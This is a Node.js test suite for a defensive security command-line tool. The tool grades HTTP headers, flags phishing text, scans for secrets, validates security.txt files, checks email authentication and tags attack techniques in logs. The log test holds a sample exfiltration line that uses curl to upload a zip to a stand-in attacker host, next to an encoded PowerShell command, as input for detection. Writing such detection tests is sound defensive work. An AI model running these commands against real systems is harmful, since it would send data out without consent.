import { test } from "node:test";
import assert from "node:assert/strict";
import { readFile } from "node:fs/promises";
import { spawn } from "node:child_process";
import path from "node:path";
import { fileURLToPath } from "node:url";

import { gradeHeaders, parseHeadersText } from "../lib/headers.js";
import { analyzePhishing } from "../lib/phishing.js";
import { scanText, maskSecret } from "../lib/secrets.js";
import { validateSecurityTxt, generateSecurityTxt } from "../lib/securitytxt.js";
import { generatePassword, checkPassword } from "../lib/password.js";
import { hashData } from "../lib/hash.js";
import { analyzeEmailHeaders } from "../lib/email.js";
import { analyzeLogs } from "../lib/logs.js";

const root = path.dirname(fileURLToPath(import.meta.url));
const fixture = (name) => readFile(path.join(root, "fixtures", name), "utf8");
const bin = path.join(root, "..", "bin", "cybershield-check.js");

function runCli(args, input) {
  return new Promise((resolve, reject) => {
    const child = spawn(process.execPath, [bin, ...args], { stdio: ["pipe", "pipe", "pipe"] });
    let stdout = "", stderr = "";
    child.stdout.on("data", (d) => { stdout += d; });
    child.stderr.on("data", (d) => { stderr += d; });
    child.on("error", reject);
    child.on("close", (code) => resolve({ code, stdout, stderr }));
    child.stdin.end(input ?? "");
  });
}

// headers
test("headers: good fixture scores A", async () => {
  const r = gradeHeaders(parseHeadersText(await fixture("headers-good.txt")));
  assert.equal(r.grade, "A");
  assert.ok(r.score >= 90);
  assert.equal(r.missing.length, 0);
});
test("headers: bad fixture scores F with fixes", async () => {
  const r = gradeHeaders(parseHeadersText(await fixture("headers-bad.txt")));
  assert.equal(r.grade, "F");
  assert.ok(r.missing.includes("content-security-policy"));
  assert.ok(r.fixSnippets.length >= 5);
});
test("headers: weak CSP/HSTS are flagged, not full marks", () => {
  const r = gradeHeaders({
    "content-security-policy": "default-src * 'unsafe-inline' 'unsafe-eval'",
    "strict-transport-security": "max-age=3600",
  });
  const csp = r.findings.find((f) => f.header === "content-security-policy");
  assert.equal(csp.status, "weak");
  assert.ok(csp.points < 25);
});

// phishing
test("phishing: dangerous fixture is CRITICAL", async () => {
  const r = analyzePhishing(await fixture("phishing-dangerous.txt"));
  assert.equal(r.severity, "CRITICAL");
  assert.ok(r.score >= 75);
  assert.ok(r.findings.some((f) => f.id === "brand-lookalike"));
});
test("phishing: benign fixture is low risk", async () => {
  const r = analyzePhishing(await fixture("phishing-benign.txt"));
  assert.ok(r.score < 25, `score was ${r.score}`);
});
test("phishing: score is deterministic", async () => {
  const text = await fixture("phishing-dangerous.txt");
  assert.equal(analyzePhishing(text).score, analyzePhishing(text).score);
});
test("phishing: raw IP + http + urgency in Dutch/Arabic", () => {
  const r = analyzePhishing("Dringend: verifieer uw account http://185.220.10.4/login");
  assert.ok(r.findings.some((f) => f.id === "raw-ip-host"));
  assert.ok(r.findings.some((f) => f.id === "urgency-language"));
  const ar = analyzePhishing("عاجل: تحقق من حسابك فوراً http://185.220.10.4/");
  assert.ok(ar.findings.some((f) => f.id === "urgency-language"));
});

// secrets
test("secrets: fixture yields masked findings, placeholder ignored", async () => {
  const findings = scanText(await fixture("secrets-sample.txt"), "fixture");
  assert.ok(findings.length >= 4, `got ${findings.length}`);
  assert.ok(findings.some((f) => f.type.includes("AWS")));
  assert.ok(findings.some((f) => f.type.includes("GitHub")));
  for (const f of findings) assert.ok(!f.masked.includes("ZZZZZZZZZZZZ"), "value must be masked");
  assert.ok(!findings.some((f) => f.masked.includes("changeme")));
});
test("secrets: Stripe-shaped key detected (built at runtime, never literal)", () => {
  const fake = "sk_" + "live_" + "A".repeat(24);
  const r = scanText("stripe_key = " + fake);
  assert.ok(r.some((f) => f.type.includes("Stripe")));
  assert.ok(!r[0].masked.includes("AAAAAAAA"));
});
test("secrets: clean text yields nothing; private key detected", () => {
  assert.equal(scanText("const x = 1;\n// nothing to see").length, 0);
  const r = scanText("-----BEGIN OPENSSH PRIVATE KEY-----");
  assert.equal(r[0].severity, "CRITICAL");
  assert.equal(maskSecret("short"), "********");
});

// security.txt
test("securitytxt: good fixture valid, expired invalid", async () => {
  const good = validateSecurityTxt(await fixture("security-good.txt"), new Date("2026-12-20T00:00:00Z"));
  assert.equal(good.valid, true);
  assert.ok(good.score >= 90);
  const expired = validateSecurityTxt(await fixture("security-expired.txt"), new Date("2026-12-20T00:00:00Z"));
  assert.equal(expired.valid, false);
  assert.ok(expired.errors.some((e) => /expired/i.test(e)));
});
test("securitytxt: missing required fields are errors; generate round-trips", () => {
  const r = validateSecurityTxt("Preferred-Languages: en\n");
  assert.equal(r.valid, false);
  assert.ok(r.errors.length >= 2);
  const generated = generateSecurityTxt({
    contact: "mailto:security@example.org", expires: "2027-12-01",
    languages: "en, nl", canonical: "https://example.org/.well-known/security.txt",
  });
  assert.equal(validateSecurityTxt(generated, new Date("2026-12-20T00:00:00Z")).valid, true);
  assert.throws(() => generateSecurityTxt({}), /contact is required/);
});

// password + hash
test("password: generation respects length/classes and is random", () => {
  const a = generatePassword({ length: 24 });
  const b = generatePassword({ length: 24 });
  assert.equal(a.password.length, 24);
  assert.notEqual(a.password, b.password);
  assert.ok(/[a-z]/.test(a.password) && /[A-Z]/.test(a.password) && /[0-9]/.test(a.password));
  const noSym = generatePassword({ length: 16, symbols: false });
  assert.ok(/^[A-Za-z0-9]+$/.test(noSym.password));
  assert.throws(() => generatePassword({ length: 4 }), /between 8 and 256/);
});
test("password: weak vs strong check", () => {
  assert.ok(checkPassword("password123").entropyBits < 40);
  const strong = checkPassword("correct-horse-battery-staple-42!Xy");
  assert.ok(strong.entropyBits >= 60);
  assert.ok(!JSON.stringify(strong).includes("correct-horse"));
});
test("hash: known SHA-256 vector and algo validation", () => {
  assert.equal(hashData("abc").digest,
    "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad");
  assert.equal(hashData("abc", "sha512").digest.length, 128);
  assert.throws(() => hashData("abc", "md5"), /unsupported/);
});

// email
test("email: bad fixture fails SPF/DKIM/DMARC and alignment", async () => {
  const r = analyzeEmailHeaders(await fixture("email-headers-bad.txt"));
  assert.equal(r.spf, "fail");
  assert.equal(r.dkim, "fail");
  assert.equal(r.dmarc, "fail");
  assert.ok(r.findings.some((f) => f.check === "From/Return-Path" && f.status === "fail"));
});
test("email: good fixture passes", async () => {
  const r = analyzeEmailHeaders(await fixture("email-headers-good.txt"));
  assert.equal(r.verdict, "LOOKS AUTHENTICATED");
});

// logs
test("logs: fixture tags MITRE techniques and escalates", async () => {
  const r = analyzeLogs(await fixture("sample.log"));
  assert.equal(r.byTechnique["T1110"], 6);
  assert.equal(r.byTechnique["T1078"], 1);
  assert.equal(r.byTechnique["T1136"], 1);
  assert.equal(r.byTechnique["T1562.001"], 1);
  assert.equal(r.severity, "CRITICAL");
});
test("logs: powershell/exfil patterns; clean log is minimal", () => {
  const r = analyzeLogs("powershell -enc aQBmAA==\ncurl -T /tmp/data.zip https://evil.example/up");
  assert.ok(r.byTechnique["T1059.001"]);
  assert.ok(r.byTechnique["T1041"]);
  assert.equal(analyzeLogs("service started\nhealth check ok").severity, "MINIMAL");
});

// CLI integration
test("cli: --help, --version, unknown command exit codes", async () => {
  assert.equal((await runCli(["--help"])).code, 0);
  const v = await runCli(["--version"]);
  assert.equal(v.code, 0);
  assert.match(v.stdout.trim(), /^\d+\.\d+\.\d+$/);
  assert.equal((await runCli(["nonsense"])).code, 2);
  assert.equal((await runCli(["headers", "--help"])).code, 0);
});
test("cli: headers --file --json and exit code", async () => {
  const good = await runCli(["headers", "--file", path.join(root, "fixtures", "headers-good.txt"), "--json"]);
  assert.equal(good.code, 0);
  assert.equal(JSON.parse(good.stdout).grade, "A");
  const bad = await runCli(["headers", "--file", path.join(root, "fixtures", "headers-bad.txt")]);
  assert.equal(bad.code, 1);
});
test("cli: phishing, secrets, securitytxt, email, logs exit codes", async () => {
  assert.equal((await runCli(["phishing", "--file", path.join(root, "fixtures", "phishing-dangerous.txt")])).code, 1);
  assert.equal((await runCli(["phishing", "hello, see https://example.org"])).code, 0);
  assert.equal((await runCli(["secrets", path.join(root, "fixtures", "secrets-sample.txt")])).code, 1);
  assert.equal((await runCli(["securitytxt", "--file", path.join(root, "fixtures", "security-expired.txt")])).code, 1);
  const gen = await runCli(["securitytxt", "generate", "--contact", "mailto:security@example.org", "--languages", "en, nl"]);
  assert.equal(gen.code, 0);
  assert.match(gen.stdout, /Contact: mailto:security@example\.org/);
  assert.equal((await runCli(["email", "--file", path.join(root, "fixtures", "email-headers-bad.txt")])).code, 1);
  assert.equal((await runCli(["logs", "--file", path.join(root, "fixtures", "sample.log")])).code, 1);
});
test("cli: password generate/check via stdin never echoes", async () => {
  const gen = await runCli(["password", "--generate", "--length", "20", "--json"]);
  assert.equal(gen.code, 0);
  assert.equal(JSON.parse(gen.stdout).password.length, 20);
  const check = await runCli(["password", "--check", "--json"], "Tr0ub4dor&3xtra-Long-Passphrase!");
  assert.ok(!check.stdout.includes("Tr0ub4dor"));
  const weak = await runCli(["password", "--check"], "password123\n");
  assert.equal(weak.code, 1);
  assert.ok(!weak.stdout.includes("password123"));
});
test("cli: hash text and file", async () => {
  const r = await runCli(["hash", "abc", "--json"]);
  assert.equal(JSON.parse(r.stdout).digest,
    "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad");
  const f = await runCli(["hash", "--file", path.join(root, "fixtures", "headers-good.txt")]);
  assert.equal(f.code, 0);
  assert.match(f.stdout, /^[0-9a-f]{64}/);
});
test("cli: secrets warns and exits 1 when a >1MB file is skipped", async () => {
  const { mkdtemp, writeFile } = await import("node:fs/promises");
  const os = await import("node:os");
  const dir = await mkdtemp(path.join(os.tmpdir(), "cs-secrets-"));
  const big = path.join(dir, "big.txt");
  await writeFile(big, "x".repeat(1024 * 1024 + 10));
  const human = await runCli(["secrets", big]);
  assert.equal(human.code, 1);
  assert.match(human.stdout, /SKIPPED/);
  const json = await runCli(["secrets", big, "--json"]);
  assert.equal(json.code, 1);
  const parsed = JSON.parse(json.stdout);
  assert.equal(parsed.skippedFiles.length, 1);
  assert.equal(parsed.scannedFiles, 0);
});
test("cli: headers invalid URL gives a clear error", async () => {
  const r = await runCli(["headers", "not-a-url"]);
  assert.equal(r.code, 2);
  assert.match(r.stderr, /invalid URL/);
});
